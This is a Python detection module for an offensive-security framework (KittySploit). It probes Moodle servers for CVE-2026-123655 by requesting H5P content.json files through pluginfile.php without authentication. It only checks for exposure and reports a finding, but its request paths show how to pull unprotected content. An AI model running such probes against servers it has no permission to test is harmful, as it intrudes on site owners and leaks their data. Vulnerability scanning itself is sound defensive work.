#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Moodle H5P pluginfile content.json disclosure (CVE-2026-123655)."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Scanner, Http_client):
    __info__ = {
        "name": "Moodle CVE-2026-123655 H5P content disclosure detect",
        "description": (
            "Detects CVE-2026-123655: unauthenticated pluginfile.php serves "
            "core_h5p content.json without access control."
        ),
        "author": ["KittySploit Team"],
        "severity": "high",
        "cve": "CVE-2026-123655",
        "references": [
            "https://moodle.org/security/advisory",
            "https://nvd.nist.gov/vuln/detail/CVE-2026-123655",
        ],
        "tags": ["web", "scanner", "moodle", "disclosure", "cve-2026-123655", "kev"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 5,
            "reversible": True,
            "approval_required": False,
            "produces": ["risk_signals"],
        },
    }

    def run(self):
        probe_missing = self.http_request(
            "GET",
            "/pluginfile.php/1/core_h5p/content/99999/content.json",
            allow_redirects=False,
        )
        if not probe_missing or int(probe_missing.status_code or 0) != 404:
            return False

        for content_id in (1, 2, 3):
            r = self.http_request(
                "GET",
                f"/pluginfile.php/1/core_h5p/content/{content_id}/content.json",
                allow_redirects=False,
            )
            if not r or int(r.status_code or 0) != 200:
                continue
            body = r.text or ""
            if not re.match(r"^\s*[\[{]", body):
                continue
            hdr = str(r.headers).lower()
            if "application/json" not in hdr or 'filename="content.json"' not in hdr:
                continue
            self.set_info(
                severity="high",
                cve="CVE-2026-123655",
                reason="Moodle exposes H5P content.json without authentication",
                content_id=content_id,
                confidence="high",
            )
            return True
        return False